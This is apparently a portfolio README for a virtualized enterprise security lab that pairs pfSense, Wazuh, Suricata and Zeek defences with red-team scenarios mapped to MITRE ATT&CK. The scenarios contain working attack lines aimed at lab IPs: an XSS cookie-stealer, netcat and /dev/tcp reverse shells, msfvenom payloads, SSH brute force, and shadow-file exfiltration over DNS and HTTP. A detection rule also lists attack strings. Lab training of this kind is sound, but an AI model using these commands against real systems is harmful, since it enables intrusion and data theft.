# 🔐 Enterprise Network Security Operations Platform (ENSOP)

> A comprehensive, virtualized enterprise network security lab combining Zero Trust architecture, perimeter defense, real-time intrusion detection, and structured penetration testing into one cohesive system.

![Platform](https://img.shields.io/badge/Platform-VirtualBox%20%7C%20VMware-blue)
![Tools](https://img.shields.io/badge/Tools-pfSense%20%7C%20Wazuh%20%7C%20Suricata%20%7C%20Kali-red)
![Framework](https://img.shields.io/badge/Framework-MITRE%20ATT%26CK%20%7C%20NIST%20CSF-green)
![Status](https://img.shields.io/badge/Status-Active-brightgreen)

---

## 📌 Project Overview

ENSOP simulates a production enterprise network environment with four integrated security layers:

| Layer | Focus | Tools |
|-------|-------|-------|
| 1 | Network Architecture & Zero Trust Segmentation | pfSense, VLANs, VPN |
| 2 | Perimeter Defense & Firewall | pfSense, Suricata IPS, GeoIP |
| 3 | Traffic Analysis & Intrusion Detection | Wazuh, Zeek, ELK Stack |
| 4 | Network Penetration Testing (Red Team) | Kali Linux, Metasploit, Burp Suite |

The attacker (Kali) sits outside the network and launches structured campaigns. The defender stack (Wazuh + Suricata + Zeek + ELK) detects, logs, and alerts on every technique. Every attack is mapped to MITRE ATT&CK.

---

## 🗺️ Network Topology

```
                          ┌─────────────────────────────────────────────┐
  [INTERNET / ATTACKER]   │              ENTERPRISE NETWORK              │
                          │                                              │
  ┌──────────────┐        │  ┌──────────────────────────────────────┐   │
  │  Kali Linux  │        │  │         pfSense Firewall              │   │
  │  (Attacker)  │◄──────►│  │  - Zone-based rules                  │   │
  │  10.0.0.5    │  WAN   │  │  - Suricata IPS (inline)             │   │
  └──────────────┘        │  │  - GeoIP blocking                    │   │
                          │  │  - VPN gateway                        │   │
                          │  └────────┬──────────┬──────────┬────────┘   │
                          │           │          │          │            │
                          │     ┌─────▼──┐  ┌───▼───┐  ┌──▼──────┐    │
                          │     │  DMZ   │  │  LAN  │  │  MGMT   │    │
                          │     │VLAN 10 │  │VLAN 20│  │ VLAN 99 │    │
                          │     └────────┘  └───────┘  └─────────┘    │
                          │          │           │           │          │
                          │   ┌──────▼──┐  ┌────▼────┐  ┌──▼──────┐  │
                          │   │  DVWA   │  │Ubuntu   │  │  Wazuh  │  │
                          │   │Web App  │  │Internal │  │  SIEM   │  │
                          │   │10.10.10.│  │10.20.20.│  │10.99.99.│  │
                          │   │   10    │  │  10/11  │  │    10   │  │
                          │   └─────────┘  └─────────┘  └─────────┘  │
                          │                                              │
                          │   ┌──────────────────────────────────────┐  │
                          │   │  Zeek + ELK Stack (Security Onion)   │  │
                          │   │  Full packet capture & dashboards    │  │
                          │   └──────────────────────────────────────┘  │
                          └─────────────────────────────────────────────┘
```

### Network Zones

| Zone | VLAN | Subnet | Purpose |
|------|------|--------|---------|
| WAN | - | 10.0.0.0/24 | Simulated internet / Attacker zone |
| DMZ | 10 | 10.10.10.0/24 | Public-facing servers (DVWA web app) |
| Internal LAN | 20 | 10.20.20.0/24 | Corporate workstations and servers |
| Management | 99 | 10.99.99.0/24 | Security tools (Wazuh, ELK) - isolated |
| Guest | 30 | 10.30.30.0/24 | Untrusted devices - internet only |

---

## 🖥️ Virtual Machines

| VM | OS | IP | Role | RAM | Storage |
|----|----|----|------|-----|---------|
| pfSense-FW | pfSense 2.7 | 10.0.0.1 / 10.10.10.1 / 10.20.20.1 / 10.99.99.1 | Firewall / Router | 1GB | 20GB |
| DVWA-Server | Ubuntu 22.04 | 10.10.10.10 | Vulnerable web app (DMZ) | 2GB | 20GB |
| Internal-01 | Ubuntu 22.04 | 10.20.20.10 | Corporate workstation | 2GB | 30GB |
| Internal-02 | Ubuntu 22.04 | 10.20.20.11 | Internal file server | 2GB | 30GB |
| Wazuh-SIEM | Ubuntu 22.04 | 10.99.99.10 | SIEM / HIDS manager | 4GB | 50GB |
| ELK-Stack | Ubuntu 22.04 | 10.99.99.11 | ELK + Zeek + dashboards | 6GB | 80GB |
| Kali-Attacker | Kali Linux | 10.0.0.5 | Red team attacker | 4GB | 50GB |

**Minimum host requirements:** 16GB RAM, 300GB free disk, quad-core CPU with VT-x enabled

---

## ⚙️ Phase 1 — Network Architecture & Zero Trust Setup

### 1.1 pfSense Installation & Interface Assignment

```bash
# After pfSense ISO boot, assign interfaces:
# WAN  -> em0  (NAT / bridged to host)
# LAN  -> em1  (Internal LAN - VLAN 20)
# DMZ  -> em2  (DMZ - VLAN 10)
# MGMT -> em3  (Management - VLAN 99)
```

### 1.2 VLAN Configuration (pfSense Web UI)

```
Interfaces > Assignments > VLANs > Add
- VLAN Tag: 10  | Interface: em2 | Description: DMZ
- VLAN Tag: 20  | Interface: em1 | Description: Internal_LAN
- VLAN Tag: 30  | Interface: em1 | Description: Guest
- VLAN Tag: 99  | Interface: em3 | Description: Management
```

### 1.3 Zero Trust Firewall Rules

The core principle: **deny all by default, allow only what is explicitly needed.**

```
# DMZ Rules (VLAN 10) - What the public web server can do
ALLOW  TCP  10.10.10.0/24  -> ANY         80,443   # Outbound web
ALLOW  TCP  10.10.10.0/24  -> 10.99.99.10 1514     # Wazuh agent reporting
BLOCK  ANY  10.10.10.0/24  -> 10.20.20.0/24  ANY   # DMZ cannot reach LAN
BLOCK  ANY  10.10.10.0/24  -> 10.99.99.0/24  ANY   # DMZ cannot reach MGMT

# LAN Rules (VLAN 20) - Internal users
ALLOW  TCP  10.20.20.0/24  -> ANY         80,443   # Web browsing
ALLOW  TCP  10.20.20.0/24  -> 10.10.10.10 80,443   # Access DMZ web app
ALLOW  TCP  10.20.20.0/24  -> 10.99.99.10 1514     # Wazuh reporting
BLOCK  ANY  10.20.20.0/24  -> 10.99.99.0/24  22    # No SSH to MGMT from LAN

# WAN Rules - What attackers can reach
ALLOW  TCP  ANY            -> 10.10.10.10  80,443   # Public web app only
BLOCK  ANY  ANY            -> 10.20.20.0/24  ANY    # No direct LAN access
BLOCK  ANY  ANY            -> 10.99.99.0/24  ANY    # No MGMT access
```

### 1.4 Suricata IPS on pfSense

```
Services > Suricata > Add Interface (WAN)
- Enable: YES
- Mode: Inline (IPS)
- Rulesets: ET Open, Snort Community Rules
- Blocked Hosts Table: pfBlockerNG
- Log to: /var/log/suricata/
```

---

## ⚙️ Phase 2 — DVWA Setup (DMZ Target)

```bash
# On DVWA-Server (Ubuntu 22.04)
sudo apt update && sudo apt install -y apache2 php php-mysqli mariadb-server git

# Clone DVWA
cd /var/www/html
sudo git clone https://github.com/digininja/DVWA.git
sudo chown -R www-data:www-data DVWA/
sudo cp DVWA/config/config.inc.php.dist DVWA/config/config.inc.php

# Configure MariaDB
sudo mysql -u root -e "CREATE DATABASE dvwa; CREATE USER 'dvwa'@'localhost' IDENTIFIED BY 'p@ssw0rd'; GRANT ALL ON dvwa.* TO 'dvwa'@'localhost';"

# Edit config
sudo nano DVWA/config/config.inc.php
# Set: $_DVWA['db_password'] = 'p@ssw0rd';
# Set: $_DVWA['default_security_level'] = 'low';

sudo systemctl restart apache2
# Access: http://10.10.10.10/DVWA/setup.php -> Create/Reset Database
```

---

## ⚙️ Phase 3 — Wazuh SIEM Deployment

```bash
# On Wazuh-SIEM server (Ubuntu 22.04)
curl -sO https://packages.wazuh.com/4.7/wazuh-install.sh
sudo bash wazuh-install.sh -a

# Default credentials: admin / <generated-password>
# Access dashboard: https://10.99.99.10

# Deploy agents on all Ubuntu VMs
# On each target VM:
curl -s https://packages.wazuh.com/key/GPG-KEY-WAZUH | gpg --no-default-keyring --keyring gnupg-ring:/usr/share/keyrings/wazuh.gpg --import
echo "deb [signed-by=/usr/share/keyrings/wazuh.gpg] https://packages.wazuh.com/4.x/apt/ stable main" | sudo tee /etc/apt/sources.list.d/wazuh.list
sudo apt update && sudo apt install -y wazuh-agent
sudo WAZUH_MANAGER="10.99.99.10" WAZUH_AGENT_NAME="$(hostname)" dpkg-reconfigure wazuh-agent
sudo systemctl start wazuh-agent
```

### Custom Wazuh Detection Rules

```xml
<!-- /var/ossec/etc/rules/local_rules.xml -->

<!-- Detect port scanning -->
<rule id="100001" level="10">
  <if_matched_sid>40101</if_matched_sid>
  <description>Port scan detected from $(srcip)</description>
  <mitre>
    <id>T1046</id>
  </mitre>
</rule>

<!-- Detect brute force on SSH -->
<rule id="100002" level="12" frequency="5" timeframe="60">
  <if_matched_sid>5760</if_matched_sid>
  <description>SSH brute force attempt - 5 failed logins in 60s from $(srcip)</description>
  <mitre>
    <id>T1110.001</id>
  </mitre>
</rule>

<!-- Detect DVWA exploitation attempt -->
<rule id="100003" level="14">
  <if_matched_sid>31101</if_matched_sid>
  <match>union select|1=1|script>|../etc/passwd|cmd.exe</match>
  <description>Web application attack detected - possible SQLi/XSS/LFI</description>
  <mitre>
    <id>T1190</id>
  </mitre>
</rule>

<!-- Detect privilege escalation -->
<rule id="100004" level="15">
  <if_group>syscheck</if_group>
  <match>/etc/sudoers|/etc/passwd|/etc/shadow</match>
  <description>Critical file modified - possible privilege escalation</description>
  <mitre>
    <id>T1548.003</id>
  </mitre>
</rule>
```

---

## ⚙️ Phase 4 — Zeek + ELK Stack

```bash
# On ELK-Stack server (Ubuntu 22.04)

# Install Zeek
echo 'deb http://download.opensuse.org/repositories/security:/zeek/xUbuntu_22.04/ /' | sudo tee /etc/apt/sources.list.d/security:zeek.list
curl -fsSL https://download.opensuse.org/repositories/security:zeek/xUbuntu_22.04/Release.key | gpg --dearmor | sudo tee /etc/apt/trusted.gpg.d/security_zeek.gpg > /dev/null
sudo apt update && sudo apt install -y zeek

# Configure Zeek to monitor network interface
sudo nano /etc/zeek/node.cfg
# [zeek]
# type=standalone
# host=localhost
# interface=eth0   <- set to your monitoring interface

# Install ELK Stack
wget -qO - https://artifacts.elastic.co/GPG-KEY-elasticsearch | sudo gpg --dearmor -o /usr/share/keyrings/elasticsearch-keyring.gpg
echo "deb [signed-by=/usr/share/keyrings/elasticsearch-keyring.gpg] https://artifacts.elastic.co/packages/8.x/apt stable main" | sudo tee /etc/apt/sources.list.d/elastic-8.x.list
sudo apt update
sudo apt install -y elasticsearch logstash kibana filebeat

# Enable and start services
sudo systemctl enable --now elasticsearch
sudo systemctl enable --now kibana
sudo systemctl enable --now logstash

# Ship Zeek logs to Logstash -> Elasticsearch
sudo filebeat modules enable zeek
sudo filebeat setup && sudo systemctl start filebeat

# Access Kibana: http://10.99.99.11:5601
```

---

## 🔴 Phase 5 — Red Team Attack Scenarios

> All attacks are performed from the Kali Linux VM (10.0.0.5) against the simulated enterprise. Each scenario maps to MITRE ATT&CK techniques.

---

### Scenario 1 — Reconnaissance

```bash
# T1595 - Active Scanning
nmap -sn 10.0.0.0/24                          # Host discovery
nmap -sV -sC -O 10.10.10.10                   # Service/version detection on DVWA
nmap -p- --min-rate 5000 10.10.10.10          # Full port scan
nmap -sU --top-ports 100 10.10.10.10          # UDP scan

# T1046 - Network Service Discovery
nmap -sV --script=banner 10.10.10.10

# T1592 - Gather Victim Host Info
whatweb http://10.10.10.10/DVWA              # Web tech fingerprinting
nikto -h http://10.10.10.10/DVWA            # Web vulnerability scan
```

---

### Scenario 2 — Web Application Exploitation (DVWA)

```bash
# T1190 - Exploit Public-Facing Application

# SQL Injection (DVWA Security: Low)
sqlmap -u "http://10.10.10.10/DVWA/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=<your_session>; security=low" \
  --dbs --tables --dump

# XSS (Stored)
# Payload in DVWA guestbook:
# <script>document.location='http://10.0.0.5:4444/steal?c='+document.cookie</script>

# Command Injection
# In DVWA command injection field:
# 127.0.0.1; cat /etc/passwd
# 127.0.0.1 && whoami
# 127.0.0.1 | nc 10.0.0.5 4444 -e /bin/bash   <- reverse shell

# File Inclusion (LFI)
# http://10.10.10.10/DVWA/vulnerabilities/fi/?page=../../../../etc/passwd
```

---

### Scenario 3 — Initial Access & Reverse Shell

```bash
# T1059 - Command and Scripting Interpreter

# Start listener on Kali
nc -lvnp 4444

# Trigger reverse shell via DVWA Command Injection:
# 127.0.0.1; bash -c 'bash -i >& /dev/tcp/10.0.0.5/4444 0>&1'

# Alternative - PHP reverse shell upload via DVWA File Upload:
# Generate payload:
msfvenom -p php/meterpreter/reverse_tcp LHOST=10.0.0.5 LPORT=4444 -f raw > shell.php

# Metasploit handler:
msfconsole
use exploit/multi/handler
set payload php/meterpreter/reverse_tcp
set LHOST 10.0.0.5
set LPORT 4444
run
```

---

### Scenario 4 — Privilege Escalation

```bash
# T1548 - Abuse Elevation Control Mechanism

# Once on DVWA server as www-data:

# Check sudo permissions
sudo -l

# SUID binaries
find / -perm -4000 -type f 2>/dev/null

# Kernel exploit check
uname -r
searchsploit linux kernel $(uname -r)

# Writable cron jobs
ls -la /etc/cron*
cat /etc/crontab

# LinPEAS automated enumeration
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

---

### Scenario 5 — Lateral Movement (Firewall Bypass Attempt)

```bash
# T1021 - Remote Services
# From compromised DVWA (10.10.10.10), attempt to reach Internal LAN

# Check if DMZ -> LAN is blocked (should be per Zero Trust rules)
ping 10.20.20.10        # Should FAIL - blocked by pfSense
nmap 10.20.20.0/24      # Should be blocked

# Attempt pivot through Kali using Meterpreter
# In meterpreter session on DVWA:
run post/multi/manage/shell_to_meterpreter
run post/multi/recon/local_exploit_suggester

# Port forwarding attempt:
portfwd add -l 8080 -p 80 -r 10.20.20.10

# Document: Zero Trust rules should block all of the above
```

---

### Scenario 6 — Credential Attacks

```bash
# T1110 - Brute Force

# SSH brute force on Internal-01
hydra -l ubuntu -P /usr/share/wordlists/rockyou.txt ssh://10.20.20.10

# Web login brute force (DVWA login page)
hydra -l admin -P /usr/share/wordlists/rockyou.txt \
  http-post-form "10.10.10.10/DVWA/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"

# Password spraying
crackmapexec ssh 10.20.20.0/24 -u userlist.txt -p 'Password123'
```

---

### Scenario 7 — Data Exfiltration Simulation

```bash
# T1041 - Exfiltration Over C2 Channel

# Simulate data collection on compromised host
find / -name "*.conf" -o -name "*.key" -o -name "*.pem" 2>/dev/null > loot.txt
cat /etc/passwd >> loot.txt
cat /etc/shadow >> loot.txt   # if root

# Exfil over DNS (bypasses some firewalls)
# Split file and encode
xxd -p loot.txt | tr -d '\n' | fold -w 32 | while read chunk; do
  nslookup $chunk.attacker-domain.com 10.0.0.5
done

# Exfil over HTTP
curl -X POST http://10.0.0.5:8080/upload -F "data=@loot.txt"
```

---

## 🗺️ MITRE ATT&CK Coverage Map

| Tactic | Technique | ID | Tool Used | Detected? |
|--------|-----------|-----|-----------|-----------|
| Reconnaissance | Active Scanning | T1595 | Nmap | Suricata + Zeek |
| Reconnaissance | Network Service Discovery | T1046 | Nmap | Suricata |
| Initial Access | Exploit Public-Facing App | T1190 | SQLmap, Burp Suite | Wazuh + Suricata |
| Execution | Command & Scripting | T1059 | Bash, PHP | Wazuh HIDS |
| Persistence | Web Shell | T1505.003 | msfvenom | Wazuh FIM |
| Privilege Escalation | Sudo Abuse | T1548.003 | Manual | Wazuh |
| Defense Evasion | File Deletion | T1070.004 | rm | Wazuh FIM |
| Credential Access | Brute Force | T1110.001 | Hydra | Wazuh |
| Lateral Movement | Remote Services | T1021 | SSH/pivot | pfSense (blocked) |
| Collection | Local Data Staging | T1074.001 | find/cat | Wazuh |
| Exfiltration | Exfil Over C2 | T1041 | curl/DNS | Zeek + Suricata |

---

## 📊 Detection Validation

After each attack scenario, verify detections in:

**Wazuh Dashboard** (`https://10.99.99.10`)
- Security Events > search by rule ID or agent name
- Verify alerts triggered for T1046, T1110, T1190, T1548

**Kibana** (`http://10.99.99.11:5601`)
- Zeek logs: `filebeat-*` index
- Filter: `event.module: zeek AND network.transport: tcp`
- Look for: conn.log (connections), http.log (web requests), dns.log (DNS queries)

**Suricata Logs** (on pfSense)
- Firewall > Suricata > Alerts
- Look for: ET SCAN, ET EXPLOIT, ET WEB_SPECIFIC categories

---

## 🔥 Firewall Rule Effectiveness Testing

```bash
# Test Zero Trust enforcement from attacker Kali

# 1. DMZ accessible (should PASS - intended)
curl http://10.10.10.10/DVWA           # PASS expected

# 2. Direct LAN access (should FAIL - Zero Trust)
nmap 10.20.20.0/24                     # BLOCKED expected

# 3. Management zone access (should FAIL)
ssh ubuntu@10.99.99.10                 # BLOCKED expected

# 4. LAN to DMZ pivot after compromise (should FAIL)
# From DVWA shell:
ping 10.20.20.10                       # BLOCKED expected

# Document all results in the report
```

---

## 📄 Deliverables

- [ ] `README.md` — This file
- [ ] `topology/` — Network diagram (draw.io XML)
- [ ] `configs/pfsense-rules.xml` — Exported pfSense config
- [ ] `configs/wazuh-rules/local_rules.xml` — Custom detection rules
- [ ] `configs/zeek/` — Zeek configuration files
- [ ] `scripts/setup-dvwa.sh` — Automated DVWA deployment
- [ ] `scripts/setup-wazuh-agent.sh` — Agent deployment script
- [ ] `scripts/attack-scenarios.sh` — Structured attack automation
- [ ] `reports/pentest-report.pdf` — Full penetration test report
- [ ] `reports/mitre-heatmap.png` — ATT&CK Navigator heatmap
- [ ] `screenshots/` — SIEM dashboards, Suricata alerts, detections

---

## 🎯 Skills Demonstrated

```
Network Architecture      ████████████████████  Zero Trust Design
Firewall Engineering      ████████████████████  pfSense + IPS Rules
Intrusion Detection       ███████████████████   Wazuh + Suricata + Zeek
SIEM Engineering          ████████████████████  ELK Stack + Dashboards
Penetration Testing       ████████████████████  Full Kill Chain
Red Team Operations       ██████████████████    MITRE ATT&CK Mapped
Python/Bash Automation    ████████████████      Scripts + Tooling
Technical Documentation   ████████████████████  Report + GitHub
```

---

## 📋 Relevant Certifications This Project Supports

- Cisco CyberOps Associate (SOC operations, log analysis)
- CompTIA Security+ (network security, threat detection)
- CompTIA Network+ (network architecture, VLANs, routing)
- CEH / OSCP (penetration testing techniques)
- GCIA / GCIH (intrusion analysis, incident handling)

---

## 📚 References

- [MITRE ATT&CK Framework](https://attack.mitre.org)
- [NIST SP 800-207 Zero Trust Architecture](https://doi.org/10.6028/NIST.SP.800-207)
- [pfSense Documentation](https://docs.netgate.com/pfsense/en/latest/)
- [Wazuh Documentation](https://documentation.wazuh.com)
- [Zeek Documentation](https://docs.zeek.org)
- [DVWA GitHub](https://github.com/digininja/DVWA)

---

> **Author:** Daniel Yewenu | Cybersecurity Analyst & Penetration Tester
> **GitHub:** github.com/Thinkersjnr1
> **LinkedIn:** linkedin.com/in/daniel-yewenu-45a370250
